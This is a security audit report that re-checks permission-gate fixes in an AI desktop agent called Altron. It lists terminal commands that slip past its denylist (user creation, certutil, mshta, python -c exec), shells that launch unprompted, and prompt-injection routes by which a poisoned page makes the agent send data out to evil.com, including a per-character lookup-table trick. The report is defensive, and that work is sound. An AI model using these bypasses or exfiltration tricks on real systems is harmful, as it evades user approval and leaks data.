# Altron Security Audit Report 2 (verification after batches 1-4)

- **Target:** HEAD `b51bb63` plus one uncommitted change (`src/agent/permissions.py` `protected_process_reason`, browser/explorer own-tree exemption) and its test.
- **Date:** 2026-12-04
- **Method:** static review by 3 read-only verifier agents (gate integrity; command execution; PIN/HUD/approvals), each told to check every original finding and then try to bypass the fix. They ran small `python -I` checks of pure permission/path functions with dummy input. No live app, network, `.env`, Telegram or browser was touched. No application code was modified.
- **Profile:** standard, scoped to the findings in `SECURITY_AUDIT_REPORT.md` and the files named in the request. Not a full re-audit: the skill's `findings.json`, coverage ledger and validators were not produced.
- **Caveat:** line numbers come from the verifiers and were not all re-read by me. Re-confirm before fixing.

## Status of the original findings

| ID | Status | Note |
|---|---|---|
| H-1 | Closed | Remaining coverage gaps: N-4 |
| H-2 | Closed | Residual exfil routes: N-2, N-3 |
| M-1 | **Partial** | Denylist still has holes: R-1, R-2 |
| M-2 | **Partial** | Shell launch / window-title gaps: R-3, R-4 |
| M-3 | Closed | Voice excluded, args-hash bound, no trust for path/shell `app_open` |
| M-4 | Closed | One process-wide counter under `_pin_lock`; side effects: N-9 |
| M-5 | Closed | Token moved to URL fragment; residual: N-8 |
| M-6 | Closed | `is_network_path` covers `\\`, `\\?\`, `\\.\`, after env expansion |
| M-7 | Closed for `/test_config` | Saved custom URL not private-checked: N-7 |
| M-8 | Closed for listed files | Extra credential locations: N-5 |
| M-9 | Closed | Masked in `clipboard_manager`; Telegram mirror and history skipped |
| L-1 | Closed | ADS name edge case: N-10 |
| L-2 | Closed for listed types | More extensions: N-6 |
| L-3 | Closed | |
| L-4 | **Not fully verified** | Command headline exists; tail/spoof issues: N-11, N-12 |
| L-5 | **Partial** | Check runs after navigation: N-13 |
| L-6 | Closed | Plus the new exemption regression: N-1 |
| L-7 | Closed | `push_hud_toast` unredacted: N-14 |
| L-8 | Closed | |
| L-9 | Closed | |
| L-10 | Closed | |
| L-11 | Closed | Edge case: N-15 |
| L-12 | **Partial** | Stale `_resume_ctx` entries: N-16 |
| NV-1 | Closed | `&|<>^%!"` rejected in `claude_code_service.py:61-70`; the stub `code.cmd` test was not run |
| NV-2 | Closed | Recipient via env var at `comms.py:415,441`; the other former interpolation sites were not individually re-read |

No High or Critical issue was found. Everything below is Medium or Low.

## Remaining issues (original findings not fully closed)

### R-1. Medium: `terminal_execute` denylist still passes destructive and execution commands
- **Where:** `src/agent/permissions.py:344-370` (`_TERMINAL_ASK`, `_QUOTE_CONCAT`)
- **Confirmed by running the function (returns False, no ask):** `cmd /c start x`, `copy a b`, `xcopy a b /y`, `sc stop svc`, `net user a b /add`, `powershell -File x.ps1`, `node -e fs.unlinkSync(1)`, `ni a`, `Stop-Service x`, `Stop-Process -Name x`, `Set-ItemProperty a b c`, `takeown /f x`, `cipher /w:C`, `python -c open(1,chr(119))`, `python -c exec(1)`.
- **By regex reading, not run:** `certutil`, `bitsadmin`, `mshta`, `wmic`, `rundll32`, `wsl rm`, `.Delete()` on a pipeline object, `iwr -OutFile`, `getattr(os,'re'+'move')`.
- **Impact:** move/delete or code execution reachable with no card and no PIN, which is the "move/delete always asks" category.
- **Fix:** ask for the unclassifiable class: `python -c`, `node -e`, `-File`, `wsl`, `cmd /c start`, `.Delete(`, `mshta`, `wmic`, `certutil`, `bitsadmin`, `rundll32`, and add `sc|net|cipher|takeown|xcopy|copy|cpi|ni`. A denylist cannot be complete; an allow-list of read-only verbs is the durable fix.

### R-2. Medium: reading sensitive files through the terminal is not checked
- **Where:** `src/agent/permissions.py:344-370` never calls `is_sensitive_path`.
- **Issue:** `type`/`cat`/`gc` on `.ssh`, `.aws` or other sensitive paths runs without a card, bypassing the sensitive-path protection that `file_read` has. This is the original M-1 "Also" item and is still open.
- **Fix:** have the terminal check ask when any argument resolves to a sensitive path.

### R-3. Medium: `app_open` of shells by other names still auto-runs
- **Where:** `src/agent/permissions.py:378-379` (`_SHELL_APPS`, whole-token match); `src/agent/tools/apps.py:183` maps "terminal" to `windowsterminal.exe`.
- **Returns False (auto-runs):** `Command Prompt`, `Terminal`, `windowsterminal`, `powershell_ise`, `bash`, `wsl`, `py`, `node`, `ssh`, `conhost`, `msiexec`. Not all were launched.
- **Fix:** add `terminal`, `windowsterminal`, `command`, `prompt`, `bash`, `wsl`, `py`, `pyw`, `powershell_ise`, `conhost`, `node`, `ssh`.

### R-4. Low-Medium: `gui_type` shell-window detection is title-based and narrow
- **Where:** `src/agent/permissions.py:397,406-410`
- **Issue:** matches only titles containing `run`, `powershell`, `pwsh`, `command prompt`, `cmd`, `windows terminal`, `wsl`, `bash`. A title of `Terminal`, `Ubuntu` or `Administrator: ...` returns False, so typed text plus Enter runs unless the text itself matches R-1's list, which has the same gaps.
- **Fix:** also match the foreground process name (`WindowsTerminal`, `conhost`, `cmd`, `powershell`, `wsl`) rather than only the title.

## New issues introduced or found in this pass

### N-1. Low: browser/explorer exemption in `protected_process_reason` (uncommitted change)
- **Where:** `src/agent/permissions.py:434-436`
- **Issue:** any process named `chrome`, `msedge`, `brave` or `firefox` skips the own-tree check, regardless of pid, so `app_close(pid=...)` can kill Altron's own HUD/CDP browser child. A binary renamed to `chrome.exe` would also skip it, but that needs a gated file write plus a launch. With `allow_explorer=True`, `window_close` can send WM_CLOSE to shell windows owned by `explorer.exe`, which may raise a shutdown dialog.
- **Impact:** a nuisance and a self-DoS of Altron's browser session; not a privilege boundary.
- **Fix (optional):** exempt only when the exe path is under a standard browser install directory, or exclude the specific CDP-launched pid.

### N-2. Low-Medium: `web_fetch` path exfiltration on a user-named host
- **Where:** `src/agent/executor.py:1250` (`_fetch_vouched`)
- **Issue:** a query-less URL on a host the user named is allowed with any path. If the user says "summarize evil.com/page", injected text can fetch `https://evil.com/<data>`.
- **Fix:** require the full URL (path included) to match, not just the host.

### N-3. Low: `web_fetch` lookup-table exfiltration
- **Where:** `src/agent/executor.py:1247`
- **Issue:** any URL that appears verbatim in a tool result is vouched. A poisoned page can list `https://evil/?c=a` ... `?c=z` and let the model pick one URL per character.
- **Fix:** vouch only URLs from the user's own message, or ask once the turn is untrusted and the URL has a query.

### N-4. Low-Medium: some untrusted sources still do not mark the turn
- **Where:** `src/agent/executor.py:261-262` (`_reads_untrusted`)
- **Issue:** `terminal_execute` file dumps (`Get-Content`, `type`, `cat` of an attacker-authored file) leave the turn clean. Also unmarked: `claude_code_run` output, `browser_video_control` (tab title), `window_control`, and file names returned by `file_search`/`file_list`.
- **Fix:** extend `_UNTRUSTED_SOURCE_RE` to those tools and to file-reading terminal verbs.

### N-5. Low: more credential locations not in the sensitive-path list
- **Where:** `src/agent/permissions.py:210-216`
- **Issue:** Opera/Vivaldi `Login Data` under Roaming, `.config\gcloud`, PSReadLine `ConsoleHost_history.txt`, `.gitconfig`, `*.ovpn`, `client_secret*.json`, `token.json`.

### N-6. Low: more risky write extensions not asked
- **Where:** `src/agent/permissions.py:319-333`
- **Issue:** `.svg`, `.chm`, `.wsc`, `.xlam`, `.pptm`, `.application`, `.settingcontent-ms`.

### N-7. Low: saved custom-provider URL is not private-address checked
- **Where:** `src/services/openai_compat.py:46-62` (`private_target_error`, called only from `/test_config` at `ui_server.py:309-316`); `/config` validates scheme only.
- **Issue:** M-7 is closed for `/test_config`, but a metadata or intranet https host saved through `/config` can still be used at chat time. `/test_config` also resolves then connects, so a short-TTL DNS rebind gives a blind POST to an internal host (needs the HUD token). Redirect handling in `openai_compat` was not checked.
- **Fix:** call `private_target_error` when saving the config or constructing the client, and pin the resolved IP.

### N-8. Low: HUD token is visible on the browser command line
- **Where:** `ui_server.py:142-144,561` (`--app=http://127.0.0.1:5000/#token=...`)
- **Issue:** readable by other processes in the session while the browser runs; on the `webbrowser.open` path it also lands in browser history. Same-user boundary accepted in report 1, but not zero.
- **Fix:** a one-time nonce exchanged for the token by POST, or document the boundary.

### N-9. Low: PIN lockout can be triggered on purpose
- **Where:** `src/agent/approvals.py:309-325`
- **Issue:** a holder of the HUD token or the Telegram owner chat can force 30 s up to 15 min lockout, during which even a correct PIN is rejected. State is memory-only, so a restart clears it. Acceptable given the preconditions; noted for awareness.

### N-10. Low: `create_and_send_pdf` alternate data stream name
- **Where:** `src/agent/tools/comms.py:28,41-46`
- **Issue:** `a.pdf:x` becomes `a.pdf:x.pdf`, passes the `exists()` check and writes a stream onto an existing PDF without a prompt.
- **Fix:** reject `:` in the filename.

### N-11. Low-Medium: approval card hides the tail of a long command
- **Where:** `src/agent/approvals.py:122-124` (`_command_card`, `text[:300]`)
- **Issue:** the ask may be triggered by text after character 300, which the card does not show.
- **Fix:** add "(N more chars not shown)" or show head plus the last 100 characters.

### N-12. Low: Unicode and newline spoofing in approval cards
- **Where:** `src/agent/approvals.py:122` (bidi and zero-width characters survive `" ".join(split())`); `:146-149` (`gmail_send_email` card interpolates `to`/`subject` raw; `file_*` cards print `name` raw).
- **Fix:** strip Unicode category Cf characters and collapse whitespace on every field shown in a card.

### N-13. Low: browser SSRF check runs after navigation
- **Where:** `src/services/browser_service.py:347-354,375`
- **Issue:** `_check_fetch_url` runs on the initial URL and again on `page.url` after the load, so the GET to an internal address is already sent (blind SSRF). Meta-refresh and JS redirects after `domcontentloaded`, `browser_read_page` and `browser_switch_tab` are not re-checked. Brave resolves DNS itself, so rebinding is possible.

### N-14. Low: `push_hud_toast` is not redacted
- **Where:** `src/services/hud_status.py:151`

### N-15. Low: `_format_env_value` mixed-quote value
- **Where:** `src/config/settings.py:135-145`
- **Issue:** a value containing both quote kinds and starting and ending with the same quote (`"a'b"`) is written unquoted, and `load_env_file` then corrupts it. API keys and PIN hashes cannot hit this.
- **Fix:** raise `ValueError` for that case.

### N-16. Low: stale `_resume_ctx` entries are replayed
- **Where:** `src/agent/executor.py:1107,1212`
- **Issue:** nothing removes an entry when an approval is denied or expires. If the same tool and args are approved in a later turn, `run_approved` resumes the old `user_message` with its old taint. Taint is OR-merged, so it fails safe; the effect is a wrong continuation.
- **Fix:** delete the context on DENIED/EXPIRED, or add a TTL.

### N-17. Low: `redact_secrets` gaps
- **Where:** `src/config/log.py:46-48`
- **Issue:** a quoted value with spaces leaks after the first space (`password: "my secret pw"`); `Authorization: Basic ...` is not matched; prose such as "the token is expired" is over-redacted. No ReDoS found (200k characters ran in 0.08 s).

## Checked and sound

- Telegram, HUD and `/config/pin` all share one PIN counter; check, verify and increment are atomic and use a monotonic clock.
- `run_approved` taking `_run_lock` does not deadlock (`_run_lock` is an RLock and the resume re-enters on the same thread).
- No route returns the HUD token; `/status` does not carry it; `index()` sends `no-store`.
- Taint is set before the tool runs; the first network terminal command is gated; session trust is blocked while the turn is untrusted.
- `web_fetch` validates the connect-time IP, re-checks redirects, disables proxies and caps reads.
- Path tricks (`.SSH`, trailing dots, ADS, `\\?\`, `%USERPROFILE%`, 8.3 short names, known-folder aliases) were caught by `is_sensitive_path` / `resolve_user_path`.
- `/approve` and `/config/pin` never echo the PIN; lockout maps to HTTP 429.

## Coverage and limitations

- Static review only; nothing run against a live Altron, Telegram, Gmail or browser. LLM compliance with injected text was not measured.
- Several verifier shell calls failed with EPERM, so some probes were done by regex reading instead of execution; those are labelled above.
- Not checked: Unicode-normalization and fullwidth-character path bypasses, `PARALLEL_SAFE` behaviour under load, `main.py` wiring, the full `executor.py` batch diff outside the gate sections, WhatsApp UIA paths other than `comms.py:415`, the exact 300-character L-4 headline on Telegram, and redirect handling inside `openai_compat`.
- Single verification pass per finding; no separate final record-verification pass.

## Suggested next batch

1. R-1, R-2, R-3, R-4 (finish M-1 and M-2).
2. N-2, N-3, N-4 (finish the H-1/H-2 residuals).
3. N-7, N-13 (SSRF on saved provider URLs and browser navigation).
4. The rest as convenient. Every fix needs a regression test; the system prompt must stay under 6,900 characters.
